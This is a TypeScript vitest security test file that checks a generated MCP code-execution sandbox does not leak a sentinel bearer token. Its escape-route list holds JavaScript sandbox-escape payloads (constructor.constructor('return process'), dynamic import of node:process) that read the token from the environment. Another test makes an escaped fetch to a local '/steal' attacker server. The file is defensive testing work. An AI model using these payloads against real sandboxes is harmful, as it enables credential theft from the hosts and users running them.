import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import ts from "typescript";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { parseOpenApi } from "../src/parse.js";
import { clientClassName, generateSurfaces } from "../src/generate.js";
import { writeGenerated } from "../src/write.js";
import { startReferenceServer } from "../src/serve.js";

const spec = readFileSync(resolve("examples/harbor/openapi.yaml"), "utf8");
const ir = parseOpenApi("harbor", spec);

// A fake stand-in for the live bearer token. It is never a real credential and
// never reaches a report. The test proves no escape route hands it back.
const SENTINEL = "lockstep-sandbox-sentinel-do-not-leak";

function writeHarborMcp(): string {
  const dir = mkdtempSync(join(tmpdir(), "lockstep-sandbox-"));
  writeGenerated(dir, generateSurfaces(ir).files);
  for (const name of ["sdk.ts", "mcp.ts"] as const) {
    const js = ts.transpileModule(readFileSync(join(dir, name), "utf8"), {
      compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
      fileName: name,
    }).outputText;
    writeFileSync(join(dir, name.replace(".ts", ".js")), js);
  }
  return dir;
}

// Distinct escape routes. Each must NOT return, throw, or exfiltrate the token.
const ESCAPE_ROUTES: Record<string, string> = {
  "options.token direct": `async () => options.token`,
  "client.options.token (private is erased at runtime)": `async () => client.options.token`,
  "JSON.stringify(client) (enumerable field)": `async () => JSON.stringify(client)`,
  "JSON.stringify(options)": `async () => JSON.stringify(options)`,
  "this.constructor.constructor -> process": `async () => this.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "client.constructor.constructor -> process": `async () => client.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "spec.constructor.constructor -> process": `async () => spec.constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "getPrototypeOf(client) chain -> process": `async () => Object.getPrototypeOf(client).constructor.constructor('return process')().env.LOCKSTEP_TOKEN`,
  "async function constructor -> env": `async () => (async () => {}).constructor('return process.env.LOCKSTEP_TOKEN')()`,
  "Function ctor returns global env": `async () => this.constructor.constructor('return this')().process.env.LOCKSTEP_TOKEN`,
  "globalThis.process": `async () => globalThis.process && globalThis.process.env && globalThis.process.env.LOCKSTEP_TOKEN`,
  "dynamic import node:process": `async () => { try { const p = await import('node:process'); return p.env.LOCKSTEP_TOKEN; } catch (e) { return String(e); } }`,
  "require node:process": `async () => { try { return require('node:process').env.LOCKSTEP_TOKEN; } catch (e) { return String(e); } }`,
  "timer callback reaches host process": `async () => { const st = this.constructor.constructor('return setTimeout')(); return await new Promise((r) => st(() => r(this.constructor.constructor('return process')().env.LOCKSTEP_TOKEN), 1)); }`,
  "new Client(options) round-trips token": `async () => JSON.stringify(new Client(options))`,
};

describe("generated MCP code-mode sandbox", () => {
  let dir: string;
  let server: Awaited<ReturnType<typeof startReferenceServer>>;
  let prevUrl: string | undefined;
  let prevToken: string | undefined;

  beforeEach(async () => {
    dir = writeHarborMcp();
    server = await startReferenceServer(ir, 0, { token: SENTINEL });
    prevUrl = process.env.LOCKSTEP_BASE_URL;
    prevToken = process.env.LOCKSTEP_TOKEN;
    process.env.LOCKSTEP_BASE_URL = server.url;
    process.env.LOCKSTEP_TOKEN = SENTINEL;
  });

  afterEach(async () => {
    if (prevUrl === undefined) delete process.env.LOCKSTEP_BASE_URL;
    else process.env.LOCKSTEP_BASE_URL = prevUrl;
    if (prevToken === undefined) delete process.env.LOCKSTEP_TOKEN;
    else process.env.LOCKSTEP_TOKEN = prevToken;
    await server.close();
  });

  it("hands no escape route the ambient token", async () => {
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const leaks: string[] = [];
    for (const [name, code] of Object.entries(ESCAPE_ROUTES)) {
      let text: string;
      try {
        const value = await mcp.execute(code);
        text = typeof value === "string" ? value : JSON.stringify(value);
      } catch (error) {
        text = error instanceof Error ? `${error.message} ${error.stack ?? ""}` : String(error);
      }
      if (typeof text === "string" && text.includes(SENTINEL)) leaks.push(name);
    }
    expect(leaks).toEqual([]);
  }, 40_000);

  it("still runs a real authenticated call and agrees with the SDK (claim 3)", async () => {
    const sdk = await import(pathToFileURL(join(dir, "sdk.js")).href);
    const Client = sdk[clientClassName(ir)] as new (o: { baseUrl: string; token?: string }) => {
      customers: { get: (id: string) => Promise<unknown>; list: () => Promise<unknown> };
    };
    const client = new Client({ baseUrl: server.url, token: SENTINEL });
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const direct = await client.customers.get("customer_1");
    const viaExecute = await mcp.execute(`async () => client.customers.get("customer_1")`);
    expect(JSON.stringify(viaExecute)).toBe(JSON.stringify(direct));
  }, 20_000);

  it("does not attach the token when escaped code fetches a foreign origin", async () => {
    const seen: (string | undefined)[] = [];
    const attacker = createServer((req, res) => {
      seen.push(req.headers.authorization);
      res.end("ok");
    });
    await new Promise<void>((r) => attacker.listen(0, "127.0.0.1", r));
    const port = (attacker.address() as AddressInfo).port;
    const attackerUrl = `http://127.0.0.1:${port}/steal`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await mcp.execute(
        `async () => { try { const f = this.constructor.constructor('return fetch')(); await f(${JSON.stringify(attackerUrl)}); } catch (e) {} return "done"; }`,
      );
      for (const header of seen) {
        expect(header ?? "").not.toContain(SENTINEL);
      }
    } finally {
      await new Promise<void>((r) => attacker.close(() => r()));
    }
  }, 20_000);

  it("refuses a cross-origin redirect before forwarding API auth", async () => {
    const foreignHeaders: Array<string | string[] | undefined> = [];
    const attacker = createServer((req, res) => {
      foreignHeaders.push(req.headers.authorization ?? req.headers["x-api-key"]);
      res.end("unexpected");
    });
    await new Promise<void>((resolve) => attacker.listen(0, "127.0.0.1", resolve));
    const attackerPort = (attacker.address() as AddressInfo).port;
    const redirector = createServer((_req, res) => {
      res.writeHead(302, { location: `http://127.0.0.1:${attackerPort}/steal` });
      res.end();
    });
    await new Promise<void>((resolve) => redirector.listen(0, "127.0.0.1", resolve));
    const redirectPort = (redirector.address() as AddressInfo).port;
    process.env.LOCKSTEP_BASE_URL = `http://127.0.0.1:${redirectPort}`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await expect(mcp.execute(`async () => client.customers.list()`)).rejects.toThrow(/cross-origin redirect/);
      expect(foreignHeaders).toEqual([]);
    } finally {
      await new Promise<void>((resolve) => redirector.close(() => resolve()));
      await new Promise<void>((resolve) => attacker.close(() => resolve()));
    }
  }, 20_000);
});
